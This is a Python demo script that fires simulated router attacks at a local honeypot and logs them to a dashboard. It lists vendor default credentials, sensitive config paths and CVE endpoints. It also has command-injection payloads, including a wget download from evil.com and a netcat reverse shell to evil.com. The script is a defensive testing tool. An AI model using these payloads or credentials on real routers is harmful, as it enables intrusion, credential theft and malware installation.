#!/usr/bin/env python3
"""
HTTP Router Honeypot Attack Demo
================================
Demonstrates attacks targeting router admin panels.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 8081
TARGET_HOST = "localhost"

# Router default credentials by vendor
ROUTER_CREDENTIALS = [
    # Generic
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "1234"),
    ("admin", ""),
    ("root", "root"),
    ("user", "user"),
    
    # Specific vendors
    ("admin", "motorola"),  # Motorola
    ("cisco", "cisco"),  # Cisco
    ("ubnt", "ubnt"),  # Ubiquiti
    ("admin", "michelangelo"),  # Digicom
    ("admin", "epicrouter"),  # SMC
    ("Admin", "Admin"),  # ZTE
    ("tmadmin", "tmadmin"),  # Thomson
    ("cusadmin", "highspeed"),  # ISP routers
    ("admin", "sky"),  # Sky routers
    ("admin", "changeme"),  # Various
    ("root", "calvin"),  # Dell iDRAC
    ("admin", "inf0"),  # Infostrada
    ("admin", "adminadmin"),  # Arris
]

# Router admin paths
ROUTER_ADMIN_PATHS = [
    "/admin",
    "/login.html",
    "/index.htm",
    "/cgi-bin/luci",
    "/Main_Login.asp",
    "/goform/login",
    "/userRpm/LoginRpm.htm",
    "/HNAP1/",
    "/management.html",
    "/cgi-bin/webproc",
]

# Configuration/sensitive paths
SENSITIVE_PATHS = [
    "/backup.cfg",
    "/config.bin",
    "/rom-0",
    "/password.cgi",
    "/getcfg.php",
    "/NETGEAR_fwpt.cfg",
    "/etc/passwd",
    "/etc/shadow",
    "/system_cfg.htm",
    "/syscmd.htm",
    "/debug.htm",
    "/cgi-bin/config.cgi",
    "/cgi-bin/export_settings.cgi",
    "/routercfg.xml",
    "/.htpasswd",
    "/wps_info.xml",
]

# Known router exploits
ROUTER_EXPLOITS = [
    ("CVE-2014-9583 - ASUS infosvr RCE", "/infosvr/command.cgi"),
    ("CVE-2017-5521 - Netgear Auth Bypass", "/currentsetting.htm"),
    ("CVE-2018-10561 - GPON Auth Bypass", "/GponForm/diag_Form?images/"),
    ("CVE-2019-11219 - D-Link RCE", "/HNAP1/"),
    ("CVE-2020-9054 - ZyXEL RCE", "/cgi-bin/webproc"),
    ("TR-064 SOAP Exploit", "/UD/act?1"),
    ("UPnP IGD Exploit", "/igd.xml"),
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "103.152.118.{}",
    "198.51.100.{}",
    "91.240.118.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def http_request(port: int, path: str, source_ip: str, 
                      method: str = "GET", data: dict = None):
    """Make HTTP request to honeypot."""
    try:
        async with httpx.AsyncClient(timeout=5.0) as client:
            headers = {"X-Forwarded-For": source_ip}
            url = f"http://{TARGET_HOST}:{port}{path}"
            
            if method == "POST":
                response = await client.post(url, data=data, headers=headers, 
                                           follow_redirects=False)
            else:
                response = await client.get(url, headers=headers)
            return response.status_code
    except:
        return None


async def log_attack(port: int, source_ip: str, attack_type: str, 
                    credentials: tuple = None, command: str = None):
    """Log attack directly to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "http",
    }
    if credentials:
        data["credentials"] = {"username": credentials[0], "password": credentials[1]}
    if command:
        data["command"] = command

    async with httpx.AsyncClient(timeout=5.0) as client:
        await client.post(f"{API_URL}/api/attacks/log", json=data)


async def demo_admin_discovery(port: int):
    """Demonstrate router admin panel discovery."""
    print(f"\n🔍 Router Admin Discovery Demo (Port {port})")
    print("=" * 50)
    print("Simulating scanner looking for admin interfaces...\n")
    
    source_ip = random_ip()
    
    for path in ROUTER_ADMIN_PATHS:
        status = await http_request(port, path, source_ip)
        status_str = f"[{status}]" if status else "[ERR]"
        print(f"  🔎 GET {path:35s} {status_str}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Scanned {len(ROUTER_ADMIN_PATHS)} admin endpoints")


async def demo_credential_attack(port: int, count: int = 15):
    """Demonstrate router credential brute force."""
    print(f"\n🔐 Router Credential Attack Demo (Port {port})")
    print("=" * 50)
    print("Simulating default credential attacks...\n")
    
    for i in range(count):
        creds = random.choice(ROUTER_CREDENTIALS)
        source_ip = random_ip()
        
        status = await http_request(port, "/login", source_ip, "POST",
                                   {"username": creds[0], "password": creds[1]})
        status_str = f"[{status}]" if status else "[ERR]"
        
        pass_display = creds[1] if creds[1] else "(empty)"
        print(f"  [{i+1:2d}/{count}] {source_ip:18s} → {creds[0]}:{pass_display} {status_str}")
        await asyncio.sleep(random.uniform(0.2, 0.4))
    
    print(f"\n✅ Tried {count} default credentials")


async def demo_config_theft(port: int):
    """Demonstrate router configuration theft."""
    print(f"\n📁 Router Config Theft Demo (Port {port})")
    print("=" * 50)
    print("Simulating attempts to download router configuration...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Try to access sensitive files
    print("  Attempting to access configuration files:")
    for path in SENSITIVE_PATHS[:10]:
        status = await http_request(port, path, source_ip)
        await log_attack(port, source_ip, "config_theft", command=f"GET {path}")
        
        status_str = f"[{status}]" if status else "[ERR]"
        
        if "backup" in path or "config" in path:
            print(f"  📦 {path:35s} {status_str} ← Config file!")
        elif "passwd" in path or "shadow" in path:
            print(f"  🔑 {path:35s} {status_str} ← Credentials!")
        else:
            print(f"  📄 {path:35s} {status_str}")
        
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Attempted to steal router configuration")


async def demo_cve_exploits(port: int):
    """Demonstrate known router CVE exploits."""
    print(f"\n🎯 Router CVE Exploits Demo (Port {port})")
    print("=" * 50)
    print("Simulating known vulnerability exploitation...\n")
    
    source_ip = random_ip()
    
    for cve, path in ROUTER_EXPLOITS:
        status = await http_request(port, path, source_ip)
        await log_attack(port, source_ip, "cve_exploit", command=f"{cve}: {path}")
        
        status_str = f"[{status}]" if status else "[ERR]"
        print(f"\n  🎯 {cve}")
        print(f"     Path: {path}")
        print(f"     Status: {status_str}")
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Attempted {len(ROUTER_EXPLOITS)} CVE exploits")


async def demo_dns_hijack(port: int):
    """Demonstrate DNS hijacking attempt via router."""
    print(f"\n🌐 Router DNS Hijack Demo (Port {port})")
    print("=" * 50)
    print("Simulating DNS settings manipulation...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Login first
    await http_request(port, "/login", source_ip, "POST",
                      {"username": "admin", "password": "admin"})
    await log_attack(port, source_ip, "authentication_success",
                    credentials=("admin", "admin"))
    print("  1️⃣  Logged into router admin panel\n")
    await asyncio.sleep(0.3)
    
    # Change DNS settings
    dns_changes = [
        ("/dns_settings.cgi", {"dns1": "185.220.101.1", "dns2": "185.220.101.2"}),
        ("/goform/SetDns", {"PrimaryDns": "185.220.101.1", "SecondaryDns": "185.220.101.2"}),
    ]
    
    print("  2️⃣  Changing DNS to attacker-controlled servers:")
    for path, params in dns_changes:
        await http_request(port, path, source_ip, "POST", params)
        await log_attack(port, source_ip, "dns_hijack", 
                        command=f"Set DNS to {params.get('dns1', params.get('PrimaryDns'))}")
        print(f"      → {path}")
        print(f"      → Primary DNS: {params.get('dns1', params.get('PrimaryDns'))}")
        await asyncio.sleep(0.2)
    
    print("\n  ⚠️  All DNS queries will now be intercepted!")
    print(f"\n✅ Demonstrated DNS hijacking attack")


async def demo_remote_command(port: int):
    """Demonstrate remote command execution via router."""
    print(f"\n💀 Router Command Injection Demo (Port {port})")
    print("=" * 50)
    print("Simulating command injection in router interface...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Command injection payloads
    injections = [
        ("/ping.cgi?ip=;id", "Basic command injection"),
        ("/cgi-bin/webcm?getpage=../../../etc/passwd", "Path traversal + read"),
        ("/debug.cgi?cmd=cat%20/etc/shadow", "Debug command execution"),
        ("/syscmd.htm?cmd=wget%20http://evil.com/bot%20-O%20/tmp/bot", "Download malware"),
        ("/goform/set_cmd?cmd=$(nc%20-e%20/bin/sh%20evil.com%204444)", "Reverse shell"),
    ]
    
    for path, desc in injections:
        status = await http_request(port, path, source_ip)
        await log_attack(port, source_ip, "command_injection", command=path)
        
        status_str = f"[{status}]" if status else "[ERR]"
        print(f"  🔴 {desc}")
        print(f"     {path[:60]}{'...' if len(path) > 60 else ''}")
        print(f"     Status: {status_str}\n")
        await asyncio.sleep(0.3)
    
    print(f"✅ Demonstrated command injection attacks")


async def demo_firmware_attack(port: int):
    """Demonstrate malicious firmware upload."""
    print(f"\n⬆️  Router Firmware Attack Demo (Port {port})")
    print("=" * 50)
    print("Simulating malicious firmware upload attempt...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Login
    await log_attack(port, source_ip, "authentication_success",
                    credentials=("admin", "admin"))
    print("  1️⃣  Authenticated to router\n")
    await asyncio.sleep(0.2)
    
    # Firmware paths
    firmware_paths = [
        "/upgrade.cgi",
        "/cgi-bin/firmware_upgrade.cgi",
        "/goform/FirmwareUpgrade",
        "/fwupdate.htm",
    ]
    
    print("  2️⃣  Locating firmware upload endpoint:")
    for path in firmware_paths:
        status = await http_request(port, path, source_ip)
        status_str = f"[{status}]" if status else "[ERR]"
        print(f"      → {path} {status_str}")
        await asyncio.sleep(0.2)
    
    # Upload malicious firmware
    print("\n  3️⃣  Uploading backdoored firmware:")
    await log_attack(port, source_ip, "malware_upload",
                    command="Uploading backdoored firmware.bin")
    print("      → firmware.bin (contains persistent backdoor)")
    print("\n  ⚠️  Router will be permanently compromised after reboot!")
    
    print(f"\n✅ Demonstrated firmware attack")


async def main():
    parser = argparse.ArgumentParser(description="HTTP Router Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Router honeypot port")
    parser.add_argument("--demo", choices=["discover", "creds", "config", "cve", "dns", "cmd", "firmware", "all"],
                        default="all", help="Demo type to run")
    parser.add_argument("--count", type=int, default=15, help="Number of credential attempts")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("     HTTP ROUTER HONEYPOT ATTACK DEMONSTRATION")
    print("=" * 60)
    print(f"Target: http://{TARGET_HOST}:{args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["discover", "all"]:
        await demo_admin_discovery(args.port)

    if args.demo in ["creds", "all"]:
        await demo_credential_attack(args.port, args.count)

    if args.demo in ["config", "all"]:
        await demo_config_theft(args.port)

    if args.demo in ["cve", "all"]:
        await demo_cve_exploits(args.port)

    if args.demo in ["dns", "all"]:
        await demo_dns_hijack(args.port)

    if args.demo in ["cmd", "all"]:
        await demo_remote_command(args.port)

    if args.demo in ["firmware", "all"]:
        await demo_firmware_attack(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
